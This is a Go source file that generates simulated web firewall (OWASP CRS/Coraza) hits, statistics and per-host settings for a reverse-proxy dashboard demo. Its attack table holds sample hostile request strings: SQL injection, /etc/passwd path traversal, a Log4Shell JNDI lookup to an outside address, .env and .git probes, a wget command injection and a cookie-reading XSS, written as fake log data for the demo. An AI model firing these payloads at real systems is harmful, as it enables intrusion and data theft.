package demo

import (
	"cmp"
	"maps"
	"math"
	"slices"
	"strconv"
	"strings"
	"time"

	"pk95core/internal/format"
)

// proxyRule is a rule of the core rule set that a request has hit.
type proxyRule struct {
	id                    int
	msg, severity, target string
	paranoia              int
	data                  string
}

// proxyAttack is a request the web firewall reacts to: how often, and which rules it hits. hosts are the
// hosts it is sent to, nil for any.
type proxyAttack struct {
	weight       int
	method, path string
	rules        []proxyRule
	hosts        []int
}

// proxyAttacks are the CRS hits, and the false alarms of the hosts that only detect.
var proxyAttacks = []proxyAttack{
	{5, "GET", "/?id=1%27%20UNION%20SELECT%20NULL,NULL,NULL--", []proxyRule{
		{942100, "SQL Injection Attack Detected via libinjection", "critical", "ARGS:id", 1, "Matched Data: 1'U found within ARGS:id: 1' UNION SELECT NULL,NULL,NULL--"},
		{942190, "Detects MSSQL code execution and information gathering attempts", "critical", "ARGS:id", 1, ""},
	}, nil},
	{5, "GET", "/index.php?file=../../../../etc/passwd", []proxyRule{
		{930100, "Path Traversal Attack (/../) or (/.. /)", "critical", "ARGS:file", 1, "Matched Data: ../ found within ARGS:file: ../../../../etc/passwd"},
		{930120, "OS File Access Attempt", "critical", "ARGS:file", 1, "Matched Data: etc/passwd found within ARGS:file: ../../../../etc/passwd"},
		{932160, "Remote Command Execution: Unix Shell Code Found", "critical", "ARGS:file", 1, ""},
	}, nil},
	{3, "GET", "/?x=${jndi:ldap://203.0.113.66:1389/a}", []proxyRule{
		{944150, "Potential Remote Command Execution: Log4j / Log4shell", "critical", "ARGS:x", 1, "Matched Data: ${jndi:ldap: found within ARGS:x"},
	}, nil},
	{6, "GET", "/", []proxyRule{
		{913100, "Found User-Agent associated with security scanner", "critical", "REQUEST_HEADERS:User-Agent", 1, "Matched Data: nuclei found within REQUEST_HEADERS:User-Agent"},
	}, nil},
	{6, "GET", "/.env", []proxyRule{
		{930130, "Restricted File Access Attempt", "critical", "REQUEST_FILENAME", 1, "Matched Data: /.env found within REQUEST_FILENAME: /.env"},
	}, nil},
	{3, "GET", "/.git/config", []proxyRule{
		{930130, "Restricted File Access Attempt", "critical", "REQUEST_FILENAME", 1, "Matched Data: /.git/ found within REQUEST_FILENAME: /.git/config"},
	}, nil},
	{3, "POST", "/cgi-bin/luci/;stok=/locale?form=country", []proxyRule{
		{932100, "Remote Command Execution: Unix Command Injection", "critical", "ARGS:country", 1, "Matched Data: ;wget found within ARGS:country"},
		{932105, "Remote Command Execution: Unix Command Injection", "critical", "ARGS:country", 1, ""},
	}, nil},
	{2, "GET", "/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array", []proxyRule{
		{933160, "PHP Injection Attack: High-Risk PHP Function Call Found", "critical", "ARGS:function", 1, "Matched Data: call_user_func_array found within ARGS:function"},
		{933150, "PHP Injection Attack: High-Risk PHP Function Name Found", "critical", "ARGS:function", 1, ""},
	}, nil},
	{3, "GET", "/search?term=%3Cscript%3Ealert(document.cookie)%3C/script%3E", []proxyRule{
		{941100, "XSS Attack Detected via libinjection", "critical", "ARGS:term", 1, "Matched Data: XSS data found within ARGS:term: <script>alert(document.cookie)</script>"},
		{941110, "XSS Filter - Category 1: Script Tag Vector", "critical", "ARGS:term", 1, ""},
		{941160, "NoScript XSS InjectionChecker: HTML Injection", "critical", "ARGS:term", 1, ""},
	}, []int{4}},
	{2, "PROPFIND", "/", []proxyRule{
		{911100, "Method is not allowed by policy", "critical", "REQUEST_METHOD", 1, "Matched Data: PROPFIND found within REQUEST_METHOD"},
	}, []int{4, 6}},
	{2, "GET", "/", []proxyRule{
		{920320, "Missing User Agent Header", "notice", "REQUEST_HEADERS", 2, ""},
	}, nil},
	{3, "PUT", "/api/v1/repos/muster/website/contents/docs/setup.md", []proxyRule{
		{941160, "NoScript XSS InjectionChecker: HTML Injection", "critical", "ARGS:json.content", 1, "Matched Data: <details found within ARGS:json.content"},
	}, []int{3}},
	{3, "GET", "/api/documents/?query=rechnung%20%26%20mahnung%20(2026)", []proxyRule{
		{942432, "Restricted SQL Character Anomaly Detection (args): # of special characters exceeded (2)", "warning", "ARGS:query", 2, "Matched Data: & found within ARGS:query"},
	}, []int{5}},
}

// proxyWafHosts are the hosts with the web firewall on and traffic, by weight.
var proxyWafHosts = []struct{ id, weight int }{{1, 30}, {2, 20}, {3, 12}, {4, 12}, {5, 8}, {6, 10}, {7, 8}}

// proxyWafHit is a hit of the web firewall.
type proxyWafHit struct {
	id, ts                     int64
	host                       proxyHost
	ip, country, method, path  string
	score, detection, paranoia int
	action                     string
	rules                      []proxyRule
}

func (e proxyWafHit) json() M {
	rules := L{}
	for _, x := range e.rules {
		rule := M{"id": x.id, "msg": x.msg, "severity": x.severity, "target": x.target, "paranoia": x.paranoia}
		if x.data != "" {
			rule["data"] = x.data
		}
		rules = append(rules, rule)
	}
	return M{"id": e.id, "ts": e.ts, "host_id": e.host.id, "domain": e.host.domains[0], "ip": e.ip, "country": e.country, "method": e.method,
		"path": e.path, "anomaly_score": e.score, "action": e.action, "rules": rules, "detection_score": e.detection, "min_paranoia": e.paranoia,
		"block_paranoia": 1}
}

const proxyWafSlot = 420_000 // one hit per 7 minutes at most

// proxyWafEvent is the hit of a 7-minute slot, about a third of the slots have one.
func proxyWafEvent(slot int64) (proxyWafHit, bool) {
	number := strconv.FormatInt(slot, 10)
	if proxyHash01("waf-"+number) > 0.36 {
		return proxyWafHit{}, false
	}
	r := newRandom("proxy-waf-" + number)
	attack := proxyPick(r, proxyAttacks, func(a proxyAttack) int { return a.weight })
	var id int
	if attack.hosts != nil {
		id = proxyOne(r, attack.hosts)
	} else {
		id = proxyPick(r, proxyWafHosts, func(h struct{ id, weight int }) int { return h.weight }).id
	}
	host, _ := proxyHostByID(id)
	e := proxyWafHit{id: slot - 4_000_000, host: host, method: attack.method, path: attack.path, paranoia: 9, action: "detect"}
	if attack.hosts != nil && (id == 3 || id == 5) { // false alarms of an employee
		e.ip, e.country = "198.51.100.41", "DE"
		if id == 3 {
			e.ip = "198.51.100.92"
		}
	} else {
		p := proxyOne(r, proxyScanners)
		e.ip, e.country = p.ip, p.country
	}
	for _, x := range attack.rules {
		points := map[string]int{"critical": 5, "warning": 3, "notice": 2}[x.severity]
		e.detection += points
		if x.paranoia <= 1 {
			e.score += points
		}
		e.paranoia = min(e.paranoia, x.paranoia)
		e.rules = append(e.rules, x)
	}
	if e.score >= 5 {
		e.rules = append(e.rules, proxyRule{949110, "Inbound Anomaly Score Exceeded (Total Score: " + strconv.Itoa(e.score) + ")", "critical", "", 0, ""})
		if host.mode == "block" {
			e.action = "block"
		}
	}
	e.ts = slot*proxyWafSlot + int64(r.Int(0, 419_999))
	return e, true
}

// proxyWafBetween are the hits between two moments (ms), newest first.
func proxyWafBetween(from, to int64) []proxyWafHit {
	var out []proxyWafHit
	for slot := to / proxyWafSlot; slot >= from/proxyWafSlot; slot-- {
		if e, ok := proxyWafEvent(slot); ok && e.ts >= from && e.ts <= to {
			out = append(out, e)
		}
	}
	return out
}

func (t proxyTraffic) wafEvents(q proxyQuery) L {
	limit := 100
	if _, ok := q["limit"]; ok {
		limit = proxyInt(q.get("limit"))
	}
	limit = max(1, min(500, limit))
	host, action, rule, country := q.get("host"), q.get("action"), q.get("rule"), q.get("country")
	ip, text := proxyTrim(q.get("ip")), strings.ToLower(proxyTrim(q.get("q")))
	out := L{}
	for slot := t.now / proxyWafSlot; slot > (t.now-30*proxyDay)/proxyWafSlot && len(out) < limit; slot-- {
		e, ok := proxyWafEvent(slot)
		if !ok || e.ts > t.now || (host != "" && strconv.Itoa(e.host.id) != host) || (action != "" && e.action != action) ||
			(rule != "" && !slices.ContainsFunc(e.rules, func(x proxyRule) bool { return x.id == proxyInt(rule) })) ||
			!strings.HasPrefix(e.ip, ip) || (country != "" && e.country != country) || !strings.Contains(strings.ToLower(e.path), text) {
			continue
		}
		out = append(out, e.json())
	}
	return out
}

func (t proxyTraffic) wafStats(q proxyQuery) M {
	to, from := t.now, t.now-proxyDay
	if s := q.get("to"); proxyIsNumber(s) {
		to = min(to, int64(proxyInt(s)))
	}
	if s := q.get("from"); proxyIsNumber(s) {
		from = max(int64(proxyInt(s)), t.now-31*proxyDay)
	}
	var events []proxyWafHit
	for _, e := range proxyWafBetween(from, to) {
		if host := q.get("host"); host == "" || strconv.Itoa(e.host.id) == host {
			events = append(events, e)
		}
	}
	type count struct {
		id    int
		name  string
		count int
	}
	var rules, hosts []*count
	byRule, byHost := map[int]*count{}, map[int]*count{}
	var levels [5]int
	bucket := int64(3_600_000)
	if to-from > 2*proxyDay {
		bucket = proxyDay
	}
	series := map[int64]*[2]int{} // hits, blocks
	blocks := 0
	for _, e := range events {
		for _, x := range e.rules {
			if byRule[x.id] == nil {
				byRule[x.id] = &count{id: x.id, name: x.msg}
				rules = append(rules, byRule[x.id])
			}
			byRule[x.id].count++
		}
		if byHost[e.host.id] == nil {
			byHost[e.host.id] = &count{id: e.host.id, name: e.host.domains[0]}
			hosts = append(hosts, byHost[e.host.id])
		}
		byHost[e.host.id].count++
		levels[e.paranoia]++
		b := e.ts / bucket * bucket
		if series[b] == nil {
			series[b] = &[2]int{}
		}
		series[b][0]++
		if e.action == "block" {
			series[b][1]++
			blocks++
		}
	}
	slices.SortStableFunc(rules, func(a, b *count) int { return cmp.Or(cmp.Compare(b.count, a.count), cmp.Compare(a.id, b.id)) })
	slices.SortStableFunc(hosts, func(a, b *count) int { return cmp.Compare(b.count, a.count) })
	topRules, topHosts, list := L{}, L{}, L{}
	for _, c := range rules[:min(10, len(rules))] {
		topRules = append(topRules, M{"rule_id": c.id, "msg": c.name, "count": c.count})
	}
	for _, c := range hosts[:min(10, len(hosts))] {
		topHosts = append(topHosts, M{"host_id": c.id, "domain": c.name, "count": c.count})
	}
	for _, ts := range slices.Sorted(maps.Keys(series)) {
		list = append(list, M{"ts": ts, "hits": series[ts][0], "blocks": series[ts][1]})
	}
	return M{"from": from, "to": to, "computed_at": t.now, "hits": len(events), "blocks": blocks, "top_rules": topRules, "top_hosts": topHosts,
		"bucket_ms": bucket, "series": list, "hits_by_paranoia": M{"1": levels[1], "2": levels[2], "3": levels[3], "4": levels[4]}}
}

func (t proxyTraffic) wafStatus() M {
	hosts := L{}
	for _, h := range proxyHosts {
		if h.kind == "proxy" {
			hosts = append(hosts, M{"host_id": h.id, "domain": h.domains[0], "mode": h.mode, "error": ""})
		}
	}
	// the office (internal networks) does not go through the firewall: about the LAN share of today
	today := time.UnixMilli(t.now).In(format.Zone)
	start := time.Date(today.Year(), today.Month(), today.Day(), 0, 0, 0, 0, format.Zone).UnixMilli()
	office := 0
	for _, x := range proxySample() {
		if x.country == "LAN" {
			office++
		}
	}
	lan := float64(office) / float64(len(proxySample()))
	return M{"module": true, "crs_version": "4.25.0", "coraza_version": "v2.6.2", "rules_loaded": true, "error": "", "hosts": hosts,
		"bypassed_today":    int(math.Round(t.between(start, t.now) * lan * 0.8)),
		"exception_targets": L{"ARGS", "ARGS_NAMES", "ARGS_GET", "ARGS_POST", "REQUEST_HEADERS", "REQUEST_COOKIES", "FILES"}}
}

var proxyWafProfiles = L{
	M{"id": "nextcloud", "label": "Nextcloud", "version": "v1.8.1", "description": "Ausschlüsse für Nextcloud: WebDAV, Dateien, Editoren, Kalender und Kontakte."},
	M{"id": "wordpress", "label": "WordPress", "version": "v1.2.0", "description": "Ausschlüsse für WordPress: Beiträge und Seiten bearbeiten, Verwaltung, REST-API."},
	M{"id": "dokuwiki", "label": "DokuWiki", "version": "v1.0.0", "description": "Ausschlüsse für DokuWiki: Seiten bearbeiten und Verwaltung."},
	M{"id": "drupal", "label": "Drupal", "version": "v1.0.0", "description": "Ausschlüsse für Drupal: Inhalte bearbeiten und Verwaltung."},
	M{"id": "phpbb", "label": "phpBB", "version": "v1.0.0", "description": "Ausschlüsse für phpBB: Beiträge schreiben und Verwaltung."},
	M{"id": "xenforo", "label": "XenForo", "version": "v1.0.0", "description": "Ausschlüsse für XenForo: Beiträge schreiben und Verwaltung."},
	M{"id": "phpmyadmin", "label": "phpMyAdmin", "version": "v1.1.0", "description": "Ausschlüsse für phpMyAdmin: SQL-Abfragen und Tabellen bearbeiten."},
}

var proxyWafGroups = func() L {
	group := func(kind, id, label, description string) M {
		return M{"id": id, "label": label, "kind": kind, "description": description}
	}
	technology := func(id, label, description string) M { return group("technology", id, label, description) }
	attack := func(id, label, description string) M { return group("attack", id, label, description) }
	return L{
		technology("php", "PHP", "Angriffe auf PHP-Anwendungen. Abschalten, wenn kein PHP hinter dem Host läuft."),
		technology("java", "Java", "Angriffe auf Java-Anwendungen (Deserialisierung, Expression Language)."),
		technology("nodejs", "Node.js und JavaScript", "Angriffe auf Node.js (Prototype Pollution, serverseitiges JavaScript)."),
		technology("shell", "Shell", "Befehle für Unix-Shells in Parametern."),
		technology("ruby", "Ruby", "Angriffe auf Ruby-Anwendungen."),
		technology("windows", "Windows und IIS", "Angriffe auf Windows, IIS, ASP.NET und PowerShell."),
		technology("unix", "Unix", "Unix-Befehle und -Dateien (etwa /etc/passwd)."),
		technology("internet-explorer", "Internet Explorer", "XSS-Muster, die nur alte Internet-Explorer-Versionen ausführen."),
		attack("sqli", "SQL-Injection", "Eingeschleuste SQL-Befehle."),
		attack("xss", "Cross-Site-Scripting", "Eingeschleustes HTML und JavaScript."),
		attack("rce", "Befehlsausführung", "Versuche, Befehle auf dem Server auszuführen."),
		attack("lfi", "Lokale Dateien", "Zugriff auf lokale Dateien, Path Traversal."),
		attack("rfi", "Entfernte Dateien", "Einbinden entfernter Dateien über URLs."),
		attack("fixation", "Session Fixation", "Vorgegebene Sitzungs-IDs in Anfragen."),
		attack("protocol", "Protokoll", "Verstöße gegen HTTP: Methoden, Content-Types, Endungen, Grenzwerte, fehlerhafte Header."),
		attack("php-injection", "PHP-Injection", "Eingeschleuster PHP-Code."),
		attack("java-injection", "Java-Injection", "Eingeschleuster Java-Code."),
		attack("generic-injection", "Allgemeine Injection", "Allgemeine Code-Injection (etwa Template- oder Ausdruckssprachen)."),
		attack("ssrf", "SSRF", "Server-Side Request Forgery über interne Adressen."),
		attack("ssti", "Template-Injection", "Server-Side Template Injection."),
		attack("multipart", "Multipart", "Manipulierte Multipart-Header bei Uploads."),
		attack("scanner", "Scanner", "Bekannte Sicherheitsscanner am User-Agent."),
		attack("deprecated-header", "Veraltete Header", "Veraltete oder gefährliche Header."),
	}
}()

// proxyLimitNames are the limits of the web firewall.
var proxyLimitNames = []string{"allowed_methods", "allowed_content_types", "restricted_extensions", "max_args", "arg_name_length", "arg_length",
	"total_arg_length", "max_file_size_kb", "combined_file_sizes_kb"}

// proxyNoLimits sets none of the limits.
func proxyNoLimits() M {
	m := M{}
	for _, name := range proxyLimitNames {
		m[name] = nil
	}
	return m
}

func proxyLimitDefaults() M {
	return M{
		"allowed_methods":       L{"GET", "HEAD", "POST", "OPTIONS"},
		"allowed_content_types": L{"application/x-www-form-urlencoded", "multipart/form-data", "text/xml", "application/xml", "application/soap+xml", "application/json"},
		"restricted_extensions": L{".asa", ".asax", ".backup", ".bak", ".bat", ".cfg", ".cmd", ".conf", ".config", ".dat", ".db", ".dll", ".ini", ".key", ".log",
			".mdb", ".old", ".pem", ".pfx", ".reg", ".sav", ".sh", ".sql", ".sqlite", ".swp", ".tmp", ".vbs"},
		"max_args": nil, "arg_name_length": nil, "arg_length": nil, "total_arg_length": nil, "max_file_size_kb": nil, "combined_file_sizes_kb": nil,
	}
}

func proxySuggestedLimits() M {
	return M{"max_args": 255, "arg_name_length": 100, "arg_length": 400, "total_arg_length": 64000, "max_file_size_kb": 1024, "combined_file_sizes_kb": 1024}
}

// proxyCentral are the central settings of the web firewall.
func proxyCentral() M {
	return M{"paranoia": 1, "detection_paranoia": 2, "anomaly_threshold": 5, "body_limit_kb": 2048,
		"disabled_groups": L{"java", "ruby", "windows", "internet-explorer"}, "limits": proxyNoLimits()}
}

func proxyWafSettings(now int64) M {
	created := now - 26*proxyDay
	return M{
		"use_internal_networks": true, "bypass_cidrs": L{"10.8.0.0/24"}, "new_host_mode": "detect", "central": proxyCentral(),
		"exceptions": L{
			M{"id": 1, "rule_id": 920350, "path_prefix": "", "note": "Monitoring ruft per IP-Adresse auf", "target": "", "created_at": created},
			M{"id": 2, "rule_id": 942100, "path_prefix": "/api/documents/", "note": "Volltextsuche in Paperless", "target": "ARGS:query", "created_at": created + 3*proxyDay},
		},
		"defaults": proxyLimitDefaults(), "suggested": proxySuggestedLimits(),
	}
}

// waf is the setting of the web firewall of a host.
func (h proxyHost) waf(now int64) M {
	created := now - int64(h.created-2)*proxyDay
	exception := func(id, rule int, prefix, note, target string) L {
		return L{M{"id": id, "rule_id": rule, "path_prefix": prefix, "note": note, "target": target, "created_at": created}}
	}
	exceptions := L{}
	switch h.id {
	case 1:
		exceptions = exception(31, 920420, "/apps/richdocuments/", "Collabora sendet eigenen Content-Type", "")
	case 3:
		exceptions = exception(11, 941160, "/muster/", "Markdown-Editor sendet HTML", "ARGS_POST:content")
	case 4:
		exceptions = exception(21, 941100, "/ajax/page/", "BookStack-Editor speichert HTML", "ARGS:html")
	}
	own := proxyCentral()
	if h.id == 3 { // Gitea keeps its own level: WebDAV-like methods for the API, larger bodies for pushes
		own = M{"paranoia": 1, "detection_paranoia": 1, "anomaly_threshold": 7, "body_limit_kb": 8192,
			"disabled_groups": L{"java", "ruby", "windows", "internet-explorer", "php"},
			"limits":          proxyBeside(M{"allowed_methods": L{"GET", "HEAD", "POST", "OPTIONS", "PUT", "PATCH", "DELETE"}}, proxyNoLimits())}
	}
	profiles, bypass := L{}, L{}
	if h.id == 1 {
		profiles = L{"nextcloud"}
	}
	if h.id == 7 {
		bypass = L{"192.168.10.60/32"}
	}
	waf := proxyBeside(own, M{"mode": h.wafMode(), "profiles": profiles, "exceptions": exceptions, "bypass_cidrs": bypass, "inherit": h.inherit,
		"error": "", "defaults": proxyLimitDefaults(), "suggested": proxySuggestedLimits()})
	waf["effective"] = own
	if h.inherit {
		waf["effective"] = proxyCentral()
	}
	return waf
}
